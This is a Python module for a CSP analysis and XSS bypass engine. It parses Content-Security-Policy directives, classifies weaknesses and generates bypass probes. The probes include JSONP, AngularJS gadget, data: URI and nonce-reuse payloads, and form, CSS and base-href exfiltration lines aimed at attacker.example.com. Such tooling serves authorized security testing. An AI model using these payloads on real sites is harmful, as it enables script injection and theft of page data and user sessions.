"""CSP analysis engine — parse, classify weaknesses, generate bypass probes.

A veteran bug hunter's CSP bypass playbook, encoded as deterministic analysis.
Parses both header-based and meta-tag CSP. Identifies exploitable weaknesses
across all directive families and generates context-appropriate bypass probes.

Weakness severity:
  BYPASS    — CSP can be fully circumvented, XSS executes as if no CSP
  WEAKEN    — CSP reduces attack surface but specific vectors remain
  INFO      — misconfiguration that doesn't directly enable XSS but signals weak posture
"""
from __future__ import annotations

import re
from dataclasses import dataclass, field
from urllib.parse import urlparse


@dataclass
class CSPWeakness:
    directive: str
    weakness: str
    severity: str          # BYPASS | WEAKEN | INFO
    bypass_vector: str     # human-readable attack description
    probe_hint: str        # probe type or payload shape the pipeline should try


@dataclass
class CSPAnalysis:
    raw: str
    source: str                      # "header" | "meta" | "none"
    directives: dict                 # directive -> list[source-expression]
    weaknesses: list[CSPWeakness] = field(default_factory=list)
    has_csp: bool = False
    report_only: bool = False
    effective_script_src: list = field(default_factory=list)
    blocks_inline: bool = False
    blocks_eval: bool = False
    has_nonce: bool = False
    has_strict_dynamic: bool = False
    nonce_value: str = ""


# Known JSONP / callback endpoints on major CDNs and services that bypass CSP
_JSONP_DOMAINS = {
    "accounts.google.com", "www.google.com", "ajax.googleapis.com",
    "cdn.jsdelivr.net", "cdnjs.cloudflare.com", "unpkg.com",
    "www.googleapis.com", "maps.googleapis.com",
    "translate.googleapis.com", "www.googletagmanager.com",
    "www.google-analytics.com", "www.gstatic.com",
    "cse.google.com", "clients1.google.com",
}

# CDNs that host Angular/Vue/React which have known script gadgets
_GADGET_CDNS = {
    "cdnjs.cloudflare.com", "cdn.jsdelivr.net", "unpkg.com",
    "ajax.googleapis.com", "code.jquery.com",
    "cdn.bootcss.com", "cdn.staticfile.org",
    "lib.baomitu.com", "libs.cdnjs.net",
}

# Patterns that indicate Angular-style gadget potential
_ANGULAR_PATTERNS = re.compile(
    r"angular[./ ]|ng-app|ng-csp|\{\{.*\}\}|v-html|:is\(|data-ng",
    re.I,
)


def parse_csp(raw: str, source: str = "header") -> CSPAnalysis:
    """Parse a CSP string into structured directives."""
    if not raw or not raw.strip():
        return CSPAnalysis(raw="", source="none", directives={}, has_csp=False)

    directives: dict[str, list[str]] = {}
    for part in raw.split(";"):
        part = part.strip()
        if not part:
            continue
        tokens = part.split()
        if not tokens:
            continue
        name = tokens[0].lower()
        values = tokens[1:]
        directives[name] = values

    report_only = source == "header-report-only"

    # Resolve effective script-src (falls back to default-src)
    script_src = directives.get("script-src", directives.get("default-src", []))

    has_nonce = any(v.startswith("'nonce-") for v in script_src)
    nonce_value = ""
    for v in script_src:
        if v.startswith("'nonce-") and v.endswith("'"):
            nonce_value = v[7:-1]
            break

    blocks_inline = (
        bool(script_src) and
        "'unsafe-inline'" not in script_src
    )
    blocks_eval = bool(script_src) and "'unsafe-eval'" not in script_src

    has_strict_dynamic = "'strict-dynamic'" in script_src

    analysis = CSPAnalysis(
        raw=raw, source=source, directives=directives,
        has_csp=True, report_only=report_only,
        effective_script_src=script_src,
        blocks_inline=blocks_inline, blocks_eval=blocks_eval,
        has_nonce=has_nonce, has_strict_dynamic=has_strict_dynamic,
        nonce_value=nonce_value,
    )

    _analyze_weaknesses(analysis)
    return analysis


def _analyze_weaknesses(a: CSPAnalysis) -> None:
    """The core bypass playbook. Each check is a real-world bypass a 20-year veteran knows."""
    w = a.weaknesses
    dirs = a.directives
    ss = a.effective_script_src

    # ── 0. Report-Only: not enforced at all ──
    if a.report_only:
        w.append(CSPWeakness(
            "report-only", "csp_report_only", "BYPASS",
            "CSP is report-only, not enforced. All scripts execute freely.",
            "standard"))
        return

    # ── 1. No CSP ──
    if not a.has_csp:
        w.append(CSPWeakness(
            "none", "no_csp", "BYPASS",
            "No Content-Security-Policy. All injection vectors are live.",
            "standard"))
        return

    # ── 2. script-src 'unsafe-inline' ──
    if "'unsafe-inline'" in ss and not a.has_strict_dynamic:
        w.append(CSPWeakness(
            "script-src", "unsafe_inline", "BYPASS",
            "unsafe-inline allows injected <script> tags and event handlers.",
            "inline_script"))

    # ── 3. script-src 'unsafe-eval' ──
    if "'unsafe-eval'" in ss:
        w.append(CSPWeakness(
            "script-src", "unsafe_eval", "WEAKEN",
            "unsafe-eval allows eval(), Function(), setTimeout(string). "
            "DOM XSS via code sinks is not blocked by CSP.",
            "eval_payload"))

    # ── 4. script-src with data: ──
    if "data:" in ss:
        w.append(CSPWeakness(
            "script-src", "data_uri", "BYPASS",
            "data: in script-src allows <script src='data:text/javascript,...'>.",
            "data_uri_script"))

    # ── 5. script-src with blob: ──
    if "blob:" in ss:
        w.append(CSPWeakness(
            "script-src", "blob_uri", "WEAKEN",
            "blob: in script-src allows Blob URL script injection via existing JS gadgets.",
            "blob_script"))

    # ── 6. Wildcard or overly broad sources ──
    if "*" in ss:
        w.append(CSPWeakness(
            "script-src", "wildcard", "BYPASS",
            "Wildcard * in script-src allows loading scripts from any origin.",
            "external_script"))

    for src in ss:
        if src.startswith("*.") or src.startswith("https://*."):
            w.append(CSPWeakness(
                "script-src", "wildcard_subdomain", "WEAKEN",
                f"Wildcard subdomain {src} — any subdomain can serve scripts. "
                "Subdomain takeover or user-content on a subdomain bypasses CSP.",
                "external_script"))
            break

    # ── 7. JSONP endpoints on whitelisted domains ──
    for src in ss:
        domain = _extract_domain(src)
        if domain in _JSONP_DOMAINS:
            w.append(CSPWeakness(
                "script-src", "jsonp_endpoint", "BYPASS",
                f"Whitelisted domain {domain} has known JSONP endpoints. "
                "Attacker controls callback parameter → arbitrary JS execution.",
                "jsonp_bypass"))
            break

    # ── 8. Script gadget CDNs (Angular/Vue/etc) ──
    for src in ss:
        domain = _extract_domain(src)
        if domain in _GADGET_CDNS:
            w.append(CSPWeakness(
                "script-src", "gadget_cdn", "WEAKEN",
                f"CDN {domain} hosts libraries with known script gadgets "
                "(AngularJS sandbox escape, jQuery .html(), Prototype.js). "
                "If the page loads one of these, CSP can be bypassed via the gadget.",
                "cdn_gadget"))
            break

    # ── 9. 'self' + file upload ──
    if "'self'" in ss:
        w.append(CSPWeakness(
            "script-src", "self_upload", "WEAKEN",
            "'self' allows scripts from same origin. If the app allows file uploads "
            "(images, PDFs, etc.), a crafted file with JS content-type can bypass CSP.",
            "self_upload"))

    # ── 10. Nonce-based CSP weaknesses ──
    if a.has_nonce:
        # Nonce in DOM (extractable via injection)
        w.append(CSPWeakness(
            "script-src", "nonce_extractable", "WEAKEN",
            "Nonce-based CSP. If nonce leaks into the DOM (e.g., in an attribute), "
            "an attacker with HTML injection can extract and reuse it.",
            "nonce_steal"))

        # base-uri not restricted → nonce'd relative scripts can be hijacked
        if "base-uri" not in dirs:
            w.append(CSPWeakness(
                "base-uri", "missing_base_uri_with_nonce", "BYPASS",
                "No base-uri directive with nonce-based CSP. Injecting <base href=attacker> "
                "redirects relative script src to attacker-controlled server, "
                "and the nonce on the existing <script> tag validates it.",
                "base_uri_hijack"))

    # ── 11. strict-dynamic analysis ──
    if a.has_strict_dynamic:
        # strict-dynamic with unsafe-inline is fine (browser ignores unsafe-inline)
        # but strict-dynamic with gadgets is dangerous
        w.append(CSPWeakness(
            "script-src", "strict_dynamic_gadget", "WEAKEN",
            "strict-dynamic trusts scripts loaded by already-trusted scripts. "
            "If any trusted script has a gadget (DOM clobbering, prototype pollution, "
            "dynamic script creation from user input), the chain bypasses CSP.",
            "strict_dynamic_chain"))

    # ── 12. Missing base-uri (without nonce, still dangerous) ──
    if "base-uri" not in dirs and not a.has_nonce:
        if "'self'" in ss or any(not v.startswith("'") for v in ss if v not in ("*", "data:", "blob:")):
            w.append(CSPWeakness(
                "base-uri", "missing_base_uri", "WEAKEN",
                "No base-uri restriction. <base> tag injection can redirect "
                "relative URLs (forms, links) to attacker-controlled origin.",
                "base_inject"))

    # ── 13. Missing object-src / plugin-types ──
    obj_src = dirs.get("object-src", dirs.get("default-src", []))
    if not obj_src or "'none'" not in obj_src:
        w.append(CSPWeakness(
            "object-src", "missing_object_src", "WEAKEN",
            "object-src not set to 'none'. Legacy plugin execution "
            "(Flash, Java, PDF with JS) may be possible.",
            "object_embed"))

    # ── 14. Missing frame-ancestors ──
    if "frame-ancestors" not in dirs:
        w.append(CSPWeakness(
            "frame-ancestors", "missing_frame_ancestors", "INFO",
            "No frame-ancestors directive. Page can be framed (clickjacking). "
            "Combined with XSS, this enables cross-origin exploitation.",
            "clickjacking"))

    # ── 15. script-src 'none' — the strong case ──
    if ss and "'none'" in ss:
        # Even script-src 'none' has edge cases
        if "style-src" not in dirs or "'unsafe-inline'" in dirs.get("style-src", []):
            w.append(CSPWeakness(
                "style-src", "css_exfiltration", "INFO",
                "script-src 'none' blocks JS but style-src allows CSS injection. "
                "CSS-based data exfiltration (attribute selectors, font loading) "
                "can leak page content without scripts.",
                "css_exfil"))

    # ── 16. Missing form-action ──
    if "form-action" not in dirs:
        w.append(CSPWeakness(
            "form-action", "missing_form_action", "WEAKEN",
            "No form-action directive. Injected <form action=attacker> can "
            "exfiltrate page content via form submission. Dangling markup attacks.",
            "form_hijack"))

    # ── 17. Overly permissive default-src ──
    default = dirs.get("default-src", [])
    if default and ("*" in default or "data:" in default or "'unsafe-inline'" in default):
        if "script-src" not in dirs:
            w.append(CSPWeakness(
                "default-src", "permissive_default", "BYPASS",
                "Overly permissive default-src without explicit script-src. "
                "Scripts inherit the permissive default.",
                "standard"))

    # ── 18. Meta tag CSP limitations ──
    if a.source == "meta":
        # report-uri and frame-ancestors are ignored in meta-tag CSP
        # Also, meta-tag CSP can be bypassed by injecting before the meta tag
        w.append(CSPWeakness(
            "meta", "meta_tag_csp", "WEAKEN",
            "CSP via <meta> tag. If injection point is before the meta tag in HTML, "
            "CSP hasn't been parsed yet and scripts execute freely. "
            "Also, frame-ancestors and report-uri are ignored in meta CSP.",
            "meta_before"))

    # ── 19. navigate-to / sandbox missing ──
    if "sandbox" not in dirs and "navigate-to" not in dirs:
        # Not directly an XSS bypass, but relevant for exploitation chain
        pass  # don't clutter with low-value findings

    # ── 20. Trusted Types not enforced ──
    if "require-trusted-types-for" not in dirs:
        w.append(CSPWeakness(
            "trusted-types", "no_trusted_types", "INFO",
            "No Trusted Types enforcement. DOM XSS sinks (innerHTML, eval, "
            "document.write) accept raw strings. Trusted Types would block "
            "unreviewed string-to-sink flows.",
            "trusted_types_absent"))

    # ── 21. script-src allows http: (mixed content) ──
    for src in ss:
        if src.startswith("http://") or src == "http:":
            w.append(CSPWeakness(
                "script-src", "http_script_src", "WEAKEN",
                f"HTTP source {src} in script-src. MITM can inject scripts "
                "if the page is served over HTTPS.",
                "mitm_script"))
            break


def _extract_domain(src: str) -> str:
    """Extract domain from a CSP source expression."""
    src = src.strip("'\"")
    if src.startswith("http://") or src.startswith("https://"):
        return urlparse(src).hostname or ""
    if src.startswith("*."):
        return src[2:]
    if "." in src and not src.startswith("'"):
        return src.split("/")[0].split(":")[0]
    return ""


def extract_csp_from_headers(headers: dict) -> CSPAnalysis | None:
    """Extract CSP from response headers (case-insensitive)."""
    lower = {k.lower(): v for k, v in headers.items()}
    if "content-security-policy" in lower:
        return parse_csp(lower["content-security-policy"], source="header")
    if "content-security-policy-report-only" in lower:
        return parse_csp(lower["content-security-policy-report-only"],
                         source="header-report-only")
    return None


def extract_csp_from_html(html_src: str) -> CSPAnalysis | None:
    """Extract CSP from <meta http-equiv="Content-Security-Policy">."""
    # Match with the same closing quote (CSP values contain single quotes like 'none')
    m = (re.search(
            r'<meta\s+http-equiv\s*=\s*["\']Content-Security-Policy["\']\s+'
            r'content\s*=\s*"([^"]+)"',
            html_src, re.I,
        ) or re.search(
            r"<meta\s+http-equiv\s*=\s*[\"']Content-Security-Policy[\"']\s+"
            r"content\s*=\s*'([^']+)'",
            html_src, re.I,
        ))
    if m:
        return parse_csp(m.group(1), source="meta")
    return None


def csp_bypass_probes(analysis: CSPAnalysis, marker: str, hit: str) -> list[tuple[str, str]]:
    """Generate CSP-bypass-specific probe payloads based on detected weaknesses.

    marker: the unique marker string
    hit: the sentinel expression (window.__X['marker']=1)
    Returns: list of (payload, note) tuples
    """
    img = f'<img src=x onerror="{hit}">'
    probes: list[tuple[str, str]] = []

    bypass_types = {w.probe_hint for w in analysis.weaknesses}

    if "standard" in bypass_types or not analysis.has_csp:
        # No CSP or report-only → standard probes work
        return []  # caller will use standard probes

    if "inline_script" in bypass_types:
        probes.append((f"<script>{hit}</script>", "csp: unsafe-inline script tag"))

    if "eval_payload" in bypass_types:
        probes.append((hit, "csp: unsafe-eval direct"))
        probes.append((f"<img src=x onerror=\"eval(atob('{_b64(hit)}'))\">",
                        "csp: eval via atob"))

    if "data_uri_script" in bypass_types:
        import base64
        b64 = base64.b64encode(hit.encode()).decode()
        probes.append(
            (f"<script src=\"data:text/javascript;base64,{b64}\"></script>",
             "csp: data: URI script"))

    if "jsonp_bypass" in bypass_types:
        # JSONP callback injection — the callback echoes our code
        probes.append(
            (f"<script src=\"https://accounts.google.com/o/oauth2/revoke?"
             f"callback={hit}\"></script>",
             "csp: JSONP callback on whitelisted Google domain"))
        probes.append(
            (f"<script src=\"https://www.google.com/complete/search?"
             f"client=chrome&jsonp={hit}\"></script>",
             "csp: JSONP on google.com autocomplete"))

    if "cdn_gadget" in bypass_types:
        probes.append(
            (f"<script src=\"https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.6.0/"
             f"angular.min.js\"></script>"
             f"<div ng-app ng-csp>{{{{{hit}}}}}</div>",
             "csp: AngularJS sandbox escape via CDN gadget"))

    if "base_uri_hijack" in bypass_types:
        probes.append(
            (f"<base href=\"https://attacker.example.com/\">{img}",
             "csp: base-uri hijack (nonce'd relative scripts)"))

    if "nonce_steal" in bypass_types and analysis.nonce_value:
        probes.append(
            (f"<script nonce=\"{analysis.nonce_value}\">{hit}</script>",
             "csp: reused nonce from DOM"))

    if "object_embed" in bypass_types:
        probes.append(
            (f"<object data=\"data:text/html,<script>{hit}</script>\"></object>",
             "csp: object-src allows embedded HTML"))
        probes.append(
            (f"<embed src=\"data:text/html,<script>{hit}</script>\">",
             "csp: embed with data: src"))

    if "meta_before" in bypass_types:
        probes.append(
            (f"<script>{hit}</script>",
             "csp: inject before meta CSP tag"))

    if "form_hijack" in bypass_types:
        probes.append(
            ("<form action=\"https://attacker.example.com/steal\"><button>Click</button></form>",
             "csp: form-action hijack (data exfil)"))

    if "css_exfil" in bypass_types:
        probes.append(
            ("<style>input[value^=\"a\"]{background:url(https://attacker.example.com/?a)}</style>",
             "csp: CSS attribute selector exfiltration"))

    if "self_upload" in bypass_types:
        probes.append(
            ("<script src=\"/uploads/evil.js\"></script>",
             "csp: 'self' script-src with uploaded JS file"))

    if "strict_dynamic_chain" in bypass_types:
        probes.append(
            (f"<script>var s=document.createElement('script');"
             f"s.textContent=\"{hit}\";document.body.appendChild(s);</script>",
             "csp: strict-dynamic chain via trusted script"))

    if "mitm_script" in bypass_types:
        probes.append(
            ("<script src=\"http://attacker.example.com/xss.js\"></script>",
             "csp: http: in script-src allows MITM"))

    return probes


def _b64(s: str) -> str:
    import base64
    return base64.b64encode(s.encode()).decode()


def analyze_modern_controls(page_source: str, headers: dict | None = None) -> dict:
    """Detect modern XSS defenses beyond CSP.

    Returns a dict of control names → detection results.
    """
    controls: dict[str, dict] = {}
    src = page_source or ""
    hdrs = headers or {}
    lower_hdrs = {k.lower(): v for k, v in hdrs.items()}

    # 1. Trusted Types
    tt_header = "require-trusted-types-for" in (
        lower_hdrs.get("content-security-policy", "").lower()
    )
    tt_meta = "require-trusted-types-for" in src.lower()
    controls["trusted_types"] = {
        "enforced": tt_header or tt_meta,
        "header": tt_header,
        "meta": tt_meta,
        "bypass_hint": (
            "Trusted Types enforced — DOM sinks require TrustedHTML/TrustedScript. "
            "Look for createPolicy with no sanitization, or default policy that passes through."
            if (tt_header or tt_meta)
            else "No Trusted Types. DOM sinks accept raw strings."
        ),
    }

    # 2. DOMPurify detection
    dp = bool(re.search(r"DOMPurify|dompurify|purify\.sanitize", src, re.I))
    dp_version = ""
    if dp:
        m = re.search(r"DOMPurify[. ]+v?(\d+\.\d+\.\d+)", src)
        if m:
            dp_version = m.group(1)
    controls["dompurify"] = {
        "detected": dp,
        "version": dp_version,
        "bypass_hint": (
            f"DOMPurify {dp_version} detected. "
            "Check for mXSS bypasses on this version, namespace confusion "
            "(SVG/MathML foreignObject), and ALLOW_* config weaknesses."
            if dp else "No DOMPurify detected."
        ),
    }

    # 3. Sanitizer API (new browser built-in)
    san_api = "new Sanitizer" in src or "setHTML(" in src or "sanitizer:" in src.lower()
    controls["sanitizer_api"] = {
        "detected": san_api,
        "bypass_hint": (
            "Browser Sanitizer API detected. Check for allowElements/allowAttributes "
            "config that permits dangerous elements (script, svg, math, iframe)."
            if san_api else "No Sanitizer API usage detected."
        ),
    }

    # 4. X-XSS-Protection header
    xxss = lower_hdrs.get("x-xss-protection", "")
    controls["x_xss_protection"] = {
        "value": xxss,
        "bypass_hint": (
            "X-XSS-Protection: 1; mode=block — deprecated Chromium XSS auditor. "
            "Removed from modern browsers. No protection."
            if "1" in xxss else
            "No X-XSS-Protection header (expected — the feature is deprecated)."
        ),
    }

    # 5. HttpOnly cookies (impact on exploitation)
    controls["cookie_flags"] = {
        "bypass_hint": "Check Set-Cookie headers for HttpOnly, Secure, SameSite flags. "
                       "HttpOnly prevents document.cookie theft but not DOM manipulation.",
    }

    # 6. CORS misconfiguration signals
    acao = lower_hdrs.get("access-control-allow-origin", "")
    controls["cors"] = {
        "allow_origin": acao,
        "bypass_hint": (
            "CORS allows * — any origin can read responses. "
            "XSS on a subdomain or partner can steal data cross-origin."
            if acao == "*" else
            f"CORS origin: {acao}" if acao else "No CORS headers."
        ),
    }

    # 7. Shadow DOM usage
    shadow = "attachShadow" in src or "shadowRoot" in src
    controls["shadow_dom"] = {
        "detected": shadow,
        "bypass_hint": (
            "Shadow DOM detected. Closed shadow roots prevent external DOM access, "
            "but innerHTML inside a shadow root is still an XSS sink. "
            "Event retargeting may leak data across shadow boundaries."
            if shadow else "No Shadow DOM usage detected."
        ),
    }

    # 8. Import Maps
    import_map = "<script type=\"importmap\"" in src or "<script type='importmap'" in src
    controls["import_maps"] = {
        "detected": import_map,
        "bypass_hint": (
            "Import maps detected. If an injection point exists before the import map, "
            "attacker can define module mappings to redirect imports to malicious URLs."
            if import_map else "No import maps detected."
        ),
    }

    # 9. Service Worker scope
    sw = "navigator.serviceWorker" in src or "serviceWorker.register" in src
    controls["service_worker"] = {
        "detected": sw,
        "bypass_hint": (
            "Service Worker registration detected. If SW script path is controllable "
            "or upload exists in SW scope, attacker can register a malicious SW that "
            "intercepts all same-origin requests persistently."
            if sw else "No Service Worker registration detected."
        ),
    }

    # 10. Subresource Integrity
    sri = "integrity=" in src
    controls["sri"] = {
        "detected": sri,
        "bypass_hint": (
            "Subresource Integrity detected on some scripts. "
            "SRI prevents CDN compromise but doesn't prevent inline XSS."
            if sri else
            "No SRI detected. CDN-hosted scripts could be tampered with "
            "if the CDN is compromised."
        ),
    }

    return controls


def summarize_csp(analysis: CSPAnalysis) -> dict:
    """Produce a structured summary suitable for findings/reports."""
    return {
        "has_csp": analysis.has_csp,
        "source": analysis.source,
        "report_only": analysis.report_only,
        "blocks_inline": analysis.blocks_inline,
        "blocks_eval": analysis.blocks_eval,
        "has_nonce": analysis.has_nonce,
        "has_strict_dynamic": analysis.has_strict_dynamic,
        "weakness_count": len(analysis.weaknesses),
        "bypass_count": sum(1 for w in analysis.weaknesses if w.severity == "BYPASS"),
        "weaknesses": [
            {"directive": w.directive, "type": w.weakness,
             "severity": w.severity, "vector": w.bypass_vector}
            for w in analysis.weaknesses
        ],
    }
